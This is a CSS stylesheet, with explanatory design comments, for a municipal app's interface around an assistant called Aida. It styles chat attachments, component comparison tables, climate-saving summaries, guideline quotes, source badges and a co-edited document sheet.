.chat-input .attach-btn:hover:not(:disabled) { background: var(--kk-gold-light); color: var(--kk-text); border-color: var(--kk-gold); }
.chat-input button:focus-visible, .att-chip button:focus-visible { outline: 2px solid var(--kk-charcoal); outline-offset: 2px; }
.att-tray { display: flex; flex-wrap: wrap; gap: 6px; padding: 10px 16px 0; background: white; border-top: 1px solid var(--kk-gray-200); }
.att-tray:empty { display: none; }
/* Ten files must not push the conversation out of the panel, and on a phone,
   where the panel has a fixed height, the tray must not be the thing that
   shrinks: at 400 px it collapsed to a 22 px sliver. The conversation scrolls. */
.att-tray { max-height: 112px; overflow-y: auto; flex-shrink: 0; }
/* A flex item's min-width defaults to its intrinsic size, so without this the
   text field refuses to give up the room the paperclip needs at narrow widths. */
.chat-input textarea { min-width: 0; }
.att-tray:not(:empty) + .chat-input { border-top: none; }
.att-chip { display: inline-flex; align-items: center; gap: 6px; max-width: 100%; min-height: 28px; padding: 3px 3px 3px 9px; border: 1px solid var(--kk-gray-200); border-radius: 999px; background: var(--kk-gray-50); font-size: 12px; line-height: 1.3; color: var(--kk-text); }
.att-chip svg { flex-shrink: 0; color: var(--kk-gray-500); }
.att-chip .att-name { overflow: hidden; text-overflow: ellipsis; white-space: nowrap; max-width: 170px; }
.att-chip .att-meta { color: var(--kk-gray-500); white-space: nowrap; }
.att-chip button { width: 22px; height: 22px; flex-shrink: 0; border-radius: 50%; border: none; background: transparent; color: var(--kk-gray-500); cursor: pointer; display: flex; align-items: center; justify-content: center; font-size: 16px; line-height: 1; padding: 0; }
.att-chip button:hover { background: var(--kk-gray-200); color: var(--kk-text); }
.att-chip.uploading { border-style: dashed; border-color: var(--kk-gray-300); }
.att-chip.failed { border-color: var(--kk-dark-red); background: rgba(181,32,31,0.06); color: var(--kk-dark-red); }
.att-chip.failed svg, .att-chip.failed .att-meta, .att-chip.failed button { color: var(--kk-dark-red); }
.att-chip.failed .att-meta { white-space: normal; }
.att-chip.failed .att-name { flex-shrink: 0; max-width: 40%; }
.msg-atts { display: flex; flex-wrap: wrap; gap: 4px; margin-top: 6px; }
.msg-atts .att-chip { background: rgba(255,255,255,0.75); border-color: var(--kk-gold); padding-right: 9px; }
.msg-atts .att-chip.removed .att-name { text-decoration: line-through; color: var(--kk-gray-500); }
/* The one moment: files held over the chat turn the whole panel into the drop target. */
.chat-container.dropping { position: relative; background: var(--kk-gold-light); outline: 2px dashed var(--kk-charcoal); outline-offset: -8px; }
.chat-container.dropping > * { opacity: 0.25; }
.chat-container.dropping::after { content: 'Släpp filerna här'; position: absolute; inset: 0; display: flex; align-items: center; justify-content: center; font-size: 16px; font-weight: 500; color: var(--kk-text); pointer-events: none; }
.chat-disclaimer { text-align: center; font-size: 12px; color: var(--kk-gray-500); padding: 6px 0 12px; }

/* === Results panel (mockup: tabs + white bg) === */
/* Same card as the chat: one border, one radius, the same warm surface. It used
   to be a bare grey column, which is what made the two panels look like they
   came from different products. */
.results-panel { width: 60%; display: flex; flex-direction: column; overflow: hidden; min-height: 0; background: var(--kk-gray-50); border: 1px solid var(--kk-gray-200); border-radius: 12px; }
.results-content { flex: 1; overflow-y: auto; padding: 20px 8px; background: var(--kk-gray-50); }

/* === Component cards (mockup style) === */
.comp-card { background: white; border: 1px solid var(--kk-gray-200); border-radius: 8px; overflow: hidden; margin-bottom: 16px; }
.comp-card-header { padding: 12px 16px; background: var(--kk-gray-100); border-bottom: 1px solid var(--kk-gray-200); }
.comp-card-header h3 { font-size: 16px; font-weight: 600; color: var(--kk-charcoal); }
.comp-table { width: 100%; border-collapse: collapse; font-size: 14px; }
.comp-table th { padding: 8px 12px; text-align: left; font-weight: 500; color: var(--kk-gray-500); font-size: 12px; border-bottom: 1px solid var(--kk-gray-200); }
.comp-table td { padding: 10px 12px; border-bottom: 1px solid var(--kk-gray-100); }
.comp-table tr:last-child td { border-bottom: none; }
.alt-row { cursor: pointer; transition: background 0.15s; }
.alt-row:hover { background: var(--kk-gray-50); }
.alt-row.selected { background: var(--kk-gold-light) !important; }
.alt-row input[type=radio] { accent-color: var(--kk-charcoal); }
/* A material type: the range over its products, which fold out under it. */
.alt-group { cursor: pointer; background: var(--kk-gray-100); }
.alt-group:hover { background: var(--kk-gray-200); }
.alt-group td { border-top: 1px solid var(--kk-gray-200); }
/* Gold edge: your choice is in here, even with the type folded away. */
.alt-group.has-choice td:first-child { box-shadow: inset 3px 0 0 var(--kk-gold); }
.group-sub { font-size: 12px; color: var(--kk-gray-500); }
.said-replace { font-size: 12px; color: var(--kk-text); margin-top: 4px; padding-left: 8px; border-left: 3px solid var(--kk-gold); }
/* Once the row is chosen it is her decision, and the note would contradict it. */
.has-choice .said-replace { display: none; }
.group-toggle { background: none; border: none; padding: 2px 6px; font: inherit; font-size: 12px; color: var(--kk-charcoal); cursor: pointer; display: inline-block; transition: transform 0.15s; }
.group-toggle[aria-expanded="true"] { transform: rotate(90deg); }
.group-toggle:focus-visible { outline: 2px solid var(--kk-charcoal); outline-offset: 2px; }
.choice-status { margin-top: 4px; font-size: 12px; color: var(--kk-gray-500); }
.undo-choice { background: none; border: none; padding: 0; font: inherit; font-size: 12px; color: var(--kk-charcoal); text-decoration: underline; cursor: pointer; }
.undo-choice:focus-visible { outline: 2px solid var(--kk-charcoal); outline-offset: 2px; }
.undo-choice:disabled { opacity: .4; cursor: not-allowed; }
.default-choice-note { font-size: 12px; color: var(--kk-gray-500); margin-top: 6px; }
@media (prefers-reduced-motion: reduce) { .group-toggle { transition: none; } }
/* Per-component usage_context — subtle callout under component name in tables */
.usage-context { margin-top: 6px; padding: 8px 12px 8px 14px; background: var(--kk-gray-50); border-left: 2px solid var(--kk-gray-300); border-radius: 0 3px 3px 0; font-size: 14px; line-height: 1.5; color: var(--kk-gray-500); font-style: normal; }
.usage-context-label { display: block; font-size: 12px; font-weight: 700; letter-spacing: 1.3px; text-transform: uppercase; color: var(--kk-gray-500); margin: 0 0 3px; }
/* Karlstads byggriktlinjer (DECISIONS 30). The guideline's own words carry the
   gold stripe, a third voice beside the user's grey and Aida's red. */
.rl-card-body { padding: 0 16px 4px; }
.rl-group { border-top: 1px solid var(--kk-gray-200); }
.rl-group:first-child { border-top: 0; }
.rl-group > summary, .rl-block > summary { cursor: pointer; color: var(--kk-charcoal); }
.rl-group > summary { padding: 12px 0; font-size: 14px; font-weight: 600; }
.rl-group > summary:focus-visible, .rl-block > summary:focus-visible { outline: 2px solid var(--kk-dark-red); outline-offset: 2px; border-radius: 2px; }
.rl-count { font-weight: 400; color: var(--kk-gray-500); }
.rl-item { padding: 0 0 14px; }
.rl-item + .rl-item { border-top: 1px dashed var(--kk-gray-200); padding-top: 12px; }
.rl-subject { font-size: 14px; font-weight: 600; color: var(--kk-charcoal); }
.rl-applies { font-size: 12px; color: var(--kk-gray-500); margin-top: 2px; font-weight: 400; }
.rl-quote { margin: 8px 0 4px; padding: 2px 0 2px 12px; border-left: 3px solid var(--kk-gold); font-size: 14px; line-height: 1.55; color: var(--kk-charcoal); max-width: 72ch; }
.rl-source { font-size: 12px; color: var(--kk-gray-500); }
.rl-note { font-size: 12px; line-height: 1.5; color: var(--kk-text); margin-top: 6px; padding: 6px 10px; background: var(--kk-cream); border-radius: 3px; max-width: 72ch; }
.rl-breaks { margin: 12px 0 4px; padding: 8px 12px; border-left: 3px solid var(--kk-dark-red); background: rgba(181,32,31,0.04); }
.rl-breaks .rl-subject { color: var(--kk-dark-red); }
.rl-breaks ul { margin: 4px 0 0 18px; font-size: 14px; }
.rl-block { margin-top: 8px; font-size: 12px; }
.rl-block > summary { font-size: 12px; font-weight: 600; padding: 2px 0; }
.rl-block-body { margin-top: 10px; padding-left: 12px; border-left: 1px solid var(--kk-gray-300); }
.rl-left { list-style: none; margin: 0 0 8px; }
.rl-left li { padding: 4px 0; font-size: 12px; }
.rl-left-name { font-weight: 600; color: var(--kk-charcoal); }
.rl-mark { font-size: 12px; font-weight: 400; color: var(--kk-gray-500); margin-top: 2px; }
.rl-mark-oklart { padding-left: 8px; border-left: 3px solid var(--kk-gold); color: var(--kk-text); }

/* === Needs analysis card (editorial pairing) === */
.needs-card { background: white; border: 1px solid var(--kk-gray-200); border-radius: 6px; overflow: hidden; margin-bottom: 16px; }
.needs-card-head { padding: 14px 20px 12px; border-bottom: 1px solid var(--kk-gray-100); display: flex; align-items: baseline; justify-content: space-between; gap: 16px; flex-wrap: wrap; }
.needs-card-title { font-size: 18px; font-weight: 700; color: var(--kk-charcoal); }
.needs-card-sub { font-size: 12px; color: var(--kk-gray-500); font-style: italic; }
.needs-body { padding: 20px 24px 22px; }
.needs-empty { padding: 16px 20px; font-size: 12px; color: var(--kk-gray-500); }

/* Voice blocks */
.voice-block { position: relative; padding: 4px 0 4px 22px; }
.voice-block + .voice-block { margin-top: 0; }
.voice-block::before { content: ''; position: absolute; left: 0; top: 6px; bottom: 6px; width: 3px; border-radius: 2px; }
.voice-user::before { background: var(--kk-gray-300); }
.voice-aida::before { background: var(--kk-dark-red); }
.voice-label { font-size: 12px; font-weight: 700; letter-spacing: 1.5px; text-transform: uppercase; margin-bottom: 6px; display: flex; align-items: center; gap: 8px; }
.voice-user .voice-label { color: var(--kk-gray-500); }
.voice-aida .voice-label { color: var(--kk-dark-red); }
.voice-label .dot { display: inline-block; width: 6px; height: 6px; border-radius: 50%; background: currentColor; opacity: 0.7; }
.voice-text { font-size: 16px; line-height: 1.6; color: var(--kk-charcoal); }
.voice-user .voice-text { color: var(--kk-text); }
.voice-text em.empty { color: var(--kk-gray-500); }

/* Transition between user and aida */
.voice-transition { margin: 12px 0 12px 22px; font-size: 12px; color: var(--kk-gray-500); display: flex; align-items: center; gap: 8px; letter-spacing: 0.3px; }
.voice-transition::before { content: ''; height: 16px; border-left: 1.5px dashed var(--kk-gray-300); margin-left: -22px; width: 22px; }

/* Inferens edit affordance */
.voice-aida { position: relative; }
.voice-aida-actions { position: absolute; top: 0; right: 0; }
.voice-aida-edit { background: none; border: 1px solid var(--kk-gray-200); border-radius: 100px; padding: 4px 11px 4px 9px; font-size: 12px; color: var(--kk-gray-500); cursor: pointer; display: inline-flex; align-items: center; gap: 6px; font-family: inherit; transition: all 0.15s; }
.voice-aida-edit:hover { background: rgba(181,32,31,0.04); border-color: var(--kk-dark-red); color: var(--kk-dark-red); }
.voice-aida-edit svg { width: 11px; height: 11px; }
.voice-aida.is-editing .voice-text { display: none; }
.voice-aida.is-editing .voice-aida-edit { display: none; }
.voice-aida-textarea { display: none; width: 100%; min-height: 140px; border: 1.5px solid var(--kk-dark-red); border-radius: 4px; padding: 12px 14px; font-family: inherit; font-size: 16px; line-height: 1.6; color: var(--kk-charcoal); background: white; resize: vertical; box-sizing: border-box; }
.voice-aida.is-editing .voice-aida-textarea { display: block; }
.voice-aida-textarea:focus { outline: none; box-shadow: 0 0 0 3px rgba(181, 32, 31, 0.15); }
.voice-aida-edit-actions { display: none; gap: 8px; margin-top: 10px; justify-content: flex-end; }
.voice-aida.is-editing .voice-aida-edit-actions { display: flex; }
.btn-na-cancel { background: none; border: 1px solid var(--kk-gray-400); color: var(--kk-gray-500); padding: 5px 14px; font-size: 12px; border-radius: 5px; cursor: pointer; font-family: inherit; }
.btn-na-save { background: var(--kk-dark-red); border: 1px solid var(--kk-dark-red); color: white; padding: 5px 14px; font-size: 12px; border-radius: 5px; cursor: pointer; font-family: inherit; }
.btn-na-save:hover { background: var(--kk-burgundy); border-color: var(--kk-burgundy); }

/* Meta blocks (assumptions + would_clarify) */
.needs-meta-row { margin-top: 22px; padding-top: 16px; border-top: 1px solid var(--kk-gray-100); display: grid; grid-template-columns: 1fr 1fr; gap: 24px; }
.needs-meta-label { font-size: 12px; font-weight: 700; letter-spacing: 1.3px; text-transform: uppercase; color: var(--kk-gray-500); margin-bottom: 6px; }
.needs-meta-list { list-style: none; margin: 0; padding: 0; font-size: 14px; line-height: 1.55; color: var(--kk-gray-500); }
.needs-meta-list li { position: relative; padding: 3px 0 3px 18px; }
.needs-meta-list li::before { position: absolute; left: 0; top: 3px; }
.needs-meta-assumptions li::before { content: '·'; font-size: 18px; line-height: 1; color: var(--kk-gray-300); }
.needs-meta-clarify li::before { content: '?'; font-style: italic; color: var(--kk-dark-red); }
@media (max-width: 640px) {
  .needs-meta-row { grid-template-columns: 1fr; gap: 16px; }
  .needs-card-head { flex-direction: column; align-items: flex-start; gap: 4px; }
  .voice-aida-actions { position: static; margin-bottom: 6px; }
}
.type-badge { display: inline-block; padding: 2px 8px; border-radius: 12px; font-size: 12px; font-weight: 600; }
.type-baseline { background: var(--kk-gray-100); color: var(--kk-charcoal); }
.type-reuse { background: var(--kk-gold-light); color: var(--kk-text); }
.type-preserve { background: var(--kk-sand); color: var(--kk-text); }
.type-optimized { background: rgba(239,125,0,0.20); color: var(--kk-text); }
/* A component Aida asked about instead of suggesting for. The row is tinted,
   not the badge: it is the one row in the card that waits on the user. */
.type-question { background: #fff; color: var(--kk-charcoal); border: 1px solid var(--kk-charcoal); padding: 1px 7px; }
.alt-question td { background: var(--kk-cream); }
.alt-question .alt-question-text { font-weight: 500; color: var(--kk-text); }
.alt-question .alt-question-hint { font-size: 12px; color: var(--kk-gray-500); margin-top: 2px; }

/* === Summary cards === */
.summary { display: grid; grid-template-columns: repeat(3, 1fr); gap: 12px; margin: 16px 0; }
.card { background: var(--kk-gray-50); border: 1px solid var(--kk-gray-200); border-radius: 8px; padding: 16px; }
.card .card-title { font-size: 12px; font-weight: 600; color: var(--kk-gray-500); text-transform: uppercase; letter-spacing: 0.5px; }
.card .value { font-size: 24px; font-weight: 700; color: var(--kk-charcoal); margin-top: 4px; }
.card .sublabel { font-size: 12px; color: var(--kk-gray-500); }
.card.saving .value { color: var(--kk-saving); }

/* Where the saving comes from (DECISIONS 32). One panel and not two more cards:
   the two figures are parts of one sum. Sand is the colour of the keep rows in
   the table above (type-preserve), orange of the climate-optimised ones. */
.saving-split { background: white; border: 1px solid var(--kk-gray-200); border-radius: 8px; padding: 16px; margin: -4px 0 16px; }
.saving-split-head { font-size: 16px; font-weight: 700; color: var(--kk-text); margin: 0; }
.saving-split-head span { font-weight: 400; font-size: 14px; }
.saving-split-bar { display: flex; gap: 2px; height: 10px; margin: 12px 0 0; }
.saving-split-bar i { flex: 1 1 0; min-width: 4px; background: var(--kk-gold); }
.saving-split-bar i + i { background: var(--kk-orange); }
.saving-split dl { display: grid; grid-template-columns: 1fr 1fr; gap: 16px; margin: 12px 0 0; }
.saving-split dl > div { padding-left: 12px; border-left: 4px solid var(--kk-gold); }
.saving-split dl > .split-material { border-left-color: var(--kk-orange); }
.saving-split dt { font-size: 14px; font-weight: 600; color: var(--kk-text); }
.saving-split dd { margin: 2px 0 0; font-size: 14px; line-height: 1.45; color: var(--kk-text); overflow-wrap: anywhere; }
.saving-split dd.figure { font-size: 20px; font-weight: 700; }

/* === Source badges === */
.source-badge { display: inline-block; padding: 2px 6px; border-radius: 4px; font-size: 12px; font-weight: 600; margin-right: 3px; }
.source-verified { background: rgba(181,32,31,0.12); color: var(--kk-text); }
.source-aggregate { background: rgba(239,125,0,0.20); color: var(--kk-text); }
.source-estimate { background: var(--kk-gold-light); color: var(--kk-text); }
/* The only outlined badge on the page. Every source badge is a filled warm pill
   because every source is one of ours; this number is not, and the difference is
   a category rather than a shade. §12.5. */
.source-manual { background: transparent; color: var(--kk-charcoal); border: 1px solid var(--kk-charcoal); }
/* The figure itself is the affordance, so a dense numeric column does not gain
   an icon per row. */
.override-open { border-bottom: 1px dotted var(--kk-gray-400); cursor: pointer; }
.override-open:hover { border-bottom-color: var(--kk-dark-red); }
.override-row td { background: var(--kk-gray-50); border-top: none; }
.override-form { display: flex; flex-wrap: wrap; gap: 8px; align-items: flex-end; padding: 4px 0 6px; text-align: left; }
.override-form label { font-size: 12px; font-weight: 500; color: var(--kk-gray-500); letter-spacing: 0.6px; text-transform: uppercase; display: block; margin-bottom: 3px; }
.override-form input { font: inherit; font-size: 14px; padding: 6px 8px; border: 1px solid var(--kk-gray-300); border-radius: 4px; background: white; }
.override-form input:focus { outline: none; border-color: var(--kk-dark-red); box-shadow: 0 0 0 2px rgba(181,32,31,0.12); }
.override-form .ov-note { flex: 1 1 280px; min-width: 200px; }
.override-form .ov-value { width: 130px; }
.override-form .ov-actions { display: flex; gap: 8px; align-items: center; flex: 0 0 auto; }
/* Lifting an override is neither the primary action nor a sibling of Avbryt, so
   it reads as a text link rather than a third chip. */
.override-form .ov-clear { border-color: transparent; text-decoration: underline; padding-left: 4px; }
.override-hint { flex-basis: 100%; font-size: 12px; color: var(--kk-gray-500); }
.override-hint.bad { color: var(--kk-dark-red); }
/* EPD-sökträffar. Capped and scrolled rather than allowed to grow: twelve hits
   would push the rest of the outcome table off screen, and the row being matched
   has to stay visible while the choice is made. */
.match-results { flex-basis: 100%; display: flex; flex-direction: column; gap: 2px; margin-top: 6px; max-height: 260px; overflow-y: auto; border: 1px solid var(--kk-gray-200); border-radius: 6px; background: white; }
/* Full-width row, not a chip: the product name is the thing being read, and a
   name truncated to fit a pill is a match nobody can verify. */
.match-hit { display: block; width: 100%; text-align: left; font: inherit; padding: 7px 10px; background: none; border: none; border-bottom: 1px solid var(--kk-gray-100); cursor: pointer; }
.match-hit:last-child { border-bottom: none; }
.match-hit:hover { background: var(--kk-gray-50); }
.match-hit:focus-visible { outline: 2px solid var(--kk-dark-red); outline-offset: -2px; }
.match-hit-name { display: block; font-size: 14px; color: var(--kk-charcoal); }
/* Owner, geography and registration number. Which of two similarly named
   products this is depends on exactly this line, so it is quiet but present. */
.match-hit-meta { display: block; font-size: 12px; color: var(--kk-gray-500); margin-top: 1px; }
.source-legend { display: flex; gap: 16px; margin: 4px 0 12px; font-size: 12px; color: var(--kk-gray-500); }
.method-label { margin: 4px 0 8px; font-size: 12px; color: var(--kk-gray-500); font-style: italic; }

/* === Buttons === */
.btn { padding: 10px 20px; background: var(--kk-dark-red); color: white; border: none; border-radius: 5px; cursor: pointer; font-size: 16px; font-weight: 600; font-family: inherit; margin-top: 12px; transition: background 0.2s; }
.btn:hover { background: var(--kk-burgundy); }
.btn:disabled { opacity: 0.4; cursor: not-allowed; }
.btn-secondary { background: white; color: var(--kk-charcoal); box-shadow: inset 0 0 0 1px var(--kk-gray-400); }
.btn-secondary:hover { background: var(--kk-gray-100); }

.section-title { font-size: 16px; font-weight: 600; margin: 16px 0 6px; color: var(--kk-charcoal); }
.report-area { background: white; border: 1px solid var(--kk-gray-200); border-radius: 8px; padding: 20px; margin-top: 16px; font-size: 16px; line-height: 1.6; max-height: 500px; overflow-y: auto; }
.report-area h1 { font-size: 20px; font-weight: 700; margin: 0 0 12px; color: var(--kk-charcoal); border-bottom: 2px solid var(--kk-gray-200); padding-bottom: 6px; }
.report-area h2 { font-size: 18px; font-weight: 600; margin: 16px 0 8px; color: var(--kk-charcoal); }
.report-area h3 { font-size: 16px; font-weight: 600; margin: 12px 0 6px; color: var(--kk-charcoal); }
.report-area p { margin: 0 0 10px; }
.report-area ul, .report-area ol { margin: 6px 0 10px; padding-left: 24px; }
.report-area li { margin-bottom: 4px; }
.report-area table { border-collapse: collapse; width: 100%; margin: 10px 0; font-size: 12px; }
.report-area table th, .report-area table td { padding: 6px 10px; border: 1px solid var(--kk-gray-200); text-align: left; }
.report-area table th { background: var(--kk-gray-100); font-weight: 600; font-size: 12px; color: var(--kk-gray-500); }
.report-area strong { font-weight: 600; }
.report-area blockquote { border-left: 3px solid var(--kk-gold); margin: 8px 0; padding: 4px 12px; background: var(--kk-cream); color: var(--kk-gray-500); font-style: italic; }
.report-area hr { border: none; border-top: 1px solid var(--kk-gray-200); margin: 16px 0; }

/* === Footer (karlstad.se: warm cream) === */
/* Was a full-width gold band. That made the least important sentence on the
   page the loudest thing on it, and it was the last surface still shouting after
   the panels went warm-neutral. Gold stays where it marks something: the top
   bar's line, the confirm bar, callouts. */
.footer { background: white; color: var(--kk-gray-500); height: 36px; display: flex; align-items: center; justify-content: center; font-size: 12px; flex-shrink: 0; border-top: 1px solid var(--kk-gray-200); }

/* === Scrollbar === */
::-webkit-scrollbar { width: 8px; }
::-webkit-scrollbar-track { background: transparent; }
::-webkit-scrollbar-thumb { background: var(--kk-gray-300); border-radius: 8px; }
::-webkit-scrollbar-thumb:hover { background: var(--kk-gray-400); }
html { scrollbar-width: thin; scrollbar-color: #D6D6D0 transparent; }

.empty-state { color: var(--kk-gray-500); text-align: center; margin-top: 80px; }
.empty-state p { font-size: 16px; }

/* === Auth overlay === */
#authOverlay { display: flex; align-items: center; justify-content: center; flex: 1; background: var(--kk-warm-bg); }
#authOverlay .login-box { background: white; border-radius: 12px; padding: 40px; width: 360px; box-shadow: 0 4px 24px rgba(0,0,0,0.08); border-top: 3px solid var(--kk-gold-light); }
#authOverlay .login-box h1 { font-size: 24px; color: var(--kk-charcoal); margin-bottom: 8px; }
#authOverlay .login-box p { font-size: 16px; color: var(--kk-gray-500); margin-bottom: 24px; }
#authOverlay .login-box input { width: 100%; padding: 12px 16px; border: 1px solid var(--kk-gray-200); border-radius: 8px; font-size: 16px; font-family: inherit; outline: none; margin-bottom: 8px; }
#authOverlay .login-box input:focus { border-color: var(--kk-dark-red); box-shadow: 0 0 0 2px rgba(181,32,31,0.15); }
#authOverlay .login-box button { width: 100%; padding: 12px; background: var(--kk-dark-red); color: white; border: none; border-radius: 5px; font-size: 16px; font-weight: 600; cursor: pointer; margin-top: 4px; font-family: inherit; }
#authOverlay .login-box button:hover { background: var(--kk-burgundy); }
#authOverlay .login-box button:disabled { opacity: 0.4; cursor: not-allowed; }
#authOverlay .error { color: var(--kk-dark-red); font-size: 12px; margin: 4px 0; }
#appContainer { display: flex; flex-direction: column; flex: 1; min-height: 0; }

/* === Dropdown menus === */
.project-btn { background: none; border: none; color: var(--kk-gray-500); font-size: 14px; cursor: pointer; display: flex; align-items: center; gap: 6px; padding: 6px 12px; border-radius: 6px; font-family: inherit; }
.project-btn:hover { background: var(--kk-gray-100); color: var(--kk-charcoal); }
.user-btn { background: none; border: none; color: var(--kk-gray-500); cursor: pointer; padding: 6px; border-radius: 50%; display: flex; align-items: center; }
.user-btn:hover { background: var(--kk-gray-100); color: var(--kk-charcoal); }
/* Starting a new run is the one action the top bar exists for, so it is the
   only filled control up there. It wears the same dark red as every primary
   button inside the app (.btn), which makes red this interface's "act" colour
   rather than a warning. Charcoal is spoken for: step circles, mode switch and
   the send button all use it, so a charcoal pill up here read as one more piece
   of progress chrome instead of a thing to press. White on #B5201F is 6.6:1,
   and the fill itself clears 3:1 against the white bar, so the pill's edge is
   visible without a border. */
.topbar-new-btn { display: inline-flex; align-items: center; gap: 6px; height: 32px; padding: 0 14px 0 10px; background: var(--kk-dark-red); color: white; border: none; border-radius: 100px; font-size: 14px; font-weight: 600; font-family: inherit; cursor: pointer; white-space: nowrap; transition: background 0.15s; }
.topbar-new-btn:hover { background: var(--kk-burgundy); }
.topbar-new-btn:focus-visible { outline: 2px solid var(--kk-charcoal); outline-offset: 2px; }
.topbar-new-btn svg { width: 14px; height: 14px; flex-shrink: 0; }
.dropdown-menu { position: absolute; top: calc(100% + 4px); background: white; border: 1px solid var(--kk-gray-200); border-radius: 8px; box-shadow: 0 4px 16px rgba(0,0,0,0.12); min-width: 220px; z-index: 100; padding: 4px 0; }
.dropdown-right { right: 0; }
.dropdown-header { padding: 8px 16px; font-size: 12px; font-weight: 600; color: var(--kk-gray-500); text-transform: uppercase; }
.dropdown-divider { border-top: 1px solid var(--kk-gray-200); margin: 4px 0; }
.dropdown-item { display: flex; align-items: center; gap: 8px; width: 100%; padding: 8px 16px; border: none; background: none; font-size: 14px; color: var(--kk-charcoal); cursor: pointer; font-family: inherit; text-align: left; }
.dropdown-item:hover { background: var(--kk-gray-50); }
.dropdown-item.active { background: var(--kk-gold-light); }

/* === Results tabs ===
   Holds tabs and nothing else again. The mode switch spent a few hours here
   between its own row and the pipeline rail; the rail is the right home,
   because the mode is a fact about the process rather than about this panel. */
.results-tabs { display: flex; border-bottom: 2px solid var(--kk-gray-200); flex-shrink: 0; background: white; border-radius: 12px 12px 0 0; }
.tab { padding: 10px 20px; background: none; border: none; font-size: 14px; font-weight: 500; color: var(--kk-gray-500); cursor: pointer; border-bottom: 2px solid transparent; margin-bottom: -2px; font-family: inherit; transition: all 0.2s; }
.tab:hover:not(:disabled) { color: var(--kk-charcoal); }
.tab.active { color: var(--kk-charcoal); border-bottom-color: var(--kk-dark-red); font-weight: 600; }
.tab:disabled { opacity: 0.35; cursor: not-allowed; }

/* === Mode switch (orchestration-redesign §12) ===
   Deliberately NOT styled like .tab. A tab answers "which part am I looking at";
   the mode answers "what shape is the whole thing". Giving them the same
   underline language would claim they are the same kind of choice.
   It lives at the right end of the pipeline rail. That row already answers
   "where is this process", and the mode answers "what shape does it take", so
   the two belong together; the steps pack left, so the right end was free.
   Same-row adjacency does not claim equivalence the way shared styling would.
   It owned a 38px row of its own until 2026-09-09, which was 7% of the results
   panel spent on a preference. */
.mode-switch { display: flex; gap: 2px; margin-left: auto; flex-shrink: 0; }
.mode-btn { padding: 4px 12px; font-size: 12px; font-weight: 500; font-family: inherit; color: var(--kk-gray-500); background: var(--kk-gray-100); border: 1px solid var(--kk-gray-200); cursor: pointer; transition: all 0.15s; }
.mode-btn:first-child { border-radius: 100px 0 0 100px; }
.mode-btn:last-child { border-radius: 0 100px 100px 0; }
.mode-btn:hover:not(.active) { color: var(--kk-charcoal); background: var(--kk-gray-200); }
.mode-btn.active { background: var(--kk-charcoal); border-color: var(--kk-charcoal); color: white; font-weight: 600; }
.mode-btn:focus-visible { outline: 2px solid var(--kk-dark-red); outline-offset: 2px; }

/* === Sheet (the Chatt mode, key 'document') ===
   One scrolling column. Sections are separated by space and a hairline, not by
   boxes: the comp-cards inside are already boxes, and nesting them would read as
   a card kit rather than a document. No numbering anywhere, because the sheet is
   explicitly not a sequence. That is the whole difference from Stegvis. */
.sheet { padding: 0 12px 40px; }
.sheet-section + .sheet-section { margin-top: 32px; padding-top: 28px; border-top: 1px solid var(--kk-gray-200); }
.sheet-head { display: flex; align-items: baseline; gap: 10px; margin-bottom: 12px; }
.sheet-head h2 { font-size: 16px; font-weight: 600; color: var(--kk-charcoal); letter-spacing: 0.01em; }
.sheet-pending { font-size: 12px; color: var(--kk-gray-500); font-weight: 400; }
.sheet-empty { border: 1px dashed var(--kk-gray-300); border-radius: 8px; padding: 18px 20px; background: white; }
.sheet-empty p { font-size: 14px; color: var(--kk-gray-500); line-height: 1.5; max-width: 60ch; }
.sheet-empty .btn { margin-top: 14px; }

/* === The open sheet (§13) ===
   Still a document, not a card kit: blocks follow each other with space between
   and nothing around them. Three things carry meaning and are marked. A quote is
   the guideline's own words, set off by a rule. A note is the user's, in the soft
   marker tint the sketch used for "från dig". A figure says where it comes from:
   a superscript number, explained under its block. Those notes are a sequence,
   which is the one reason anything here is numbered. Estimates reuse the badge
   the tables already use for Est., so one mark means one thing across Aida. */
/* Text keeps a reading measure. The calculation's sections do not: their tables
   need the width they have in Stegvis, and they sit on the same 12px edge. A
   section is set off like one on the Stegvis sheet, by space and a hairline, and
   so are the sections still waiting after the sheet. */
.open-sheet { padding: 0 12px; }
.open-sheet > .sheet-block:not(.sheet-block-model), .open-sheet > .sheet-add, .open-sheet > .sheet-empty { max-width: 72ch; }
.sheet-block + .sheet-block { margin-top: 22px; }
.sheet-block-model > .sheet { padding: 0; }
.sheet-block + .sheet-block-model, .sheet-block-model + .sheet-block, .open-sheet + .sheet {
  margin-top: 32px; padding-top: 28px; border-top: 1px solid var(--kk-gray-200); }
.sheet-text { font-size: 16px; line-height: 1.6; color: var(--kk-charcoal); }
.sheet-text h1, .sheet-text h2, .sheet-text h3 { font-size: 16px; font-weight: 600; margin: 14px 0 6px; }
.sheet-text > :first-child { margin-top: 0; }
.sheet-text p { margin: 0 0 8px; }
.sheet-text ul, .sheet-text ol { padding-left: 20px; margin: 0 0 8px; }
.sheet-table-wrap { overflow-x: auto; }
.sheet-table { border-collapse: collapse; width: 100%; font-size: 14px; }
.sheet-table th { text-align: left; font-weight: 600; color: var(--kk-gray-500); padding: 6px 12px 6px 0; border-bottom: 1px solid var(--kk-gray-300); }
.sheet-table td { padding: 7px 12px 7px 0; border-bottom: 1px solid var(--kk-gray-200); vertical-align: top; color: var(--kk-charcoal); }
.sheet-quote { margin: 0; padding: 2px 0 2px 14px; border-left: 3px solid var(--kk-dark-red); }
.sheet-quote p { font-size: 16px; line-height: 1.6; color: var(--kk-charcoal); margin: 0 0 6px; }
.sheet-quote footer { font-size: 12px; color: var(--kk-gray-500); }
.sheet-block-note { background: var(--kk-cream); border-radius: 6px; padding: 10px 14px; }
.sheet-block-who { font-size: 12px; color: var(--kk-text); margin-bottom: 4px; }
.claim { white-space: nowrap; font-variant-numeric: tabular-nums; }
.claim .source-badge { margin-left: 3px; }
.claim-ref { font-size: 12px; color: var(--kk-gray-500); margin-left: 1px; }
.claim-missing { color: var(--kk-dark-red); }
.claim-notes { margin: 8px 0 0; padding-left: 18px; font-size: 12px; line-height: 1.5; color: var(--kk-gray-500); }
.sheet-add { margin-top: 24px; }
.note-input { width: 100%; font: inherit; font-size: 16px; line-height: 1.5; padding: 8px 10px; border: 1px solid var(--kk-gray-300); border-radius: 6px; resize: vertical; }
.note-input:focus-visible { outline: 2px solid var(--kk-dark-red); outline-offset: 1px; }
.note-actions { margin-top: 8px; }
/* Co-editing (§13.5). The actions are quiet words at the block's edge, there when
   you look for them and out of the reading line otherwise. A suggestion is not
   yet part of the document, so it is drawn as a draft: a dashed outline in the
   accent, around exactly what Godta would put in place. */
.sheet-block-actions { float: right; display: flex; gap: 12px; margin: -1px 0 4px 16px; }
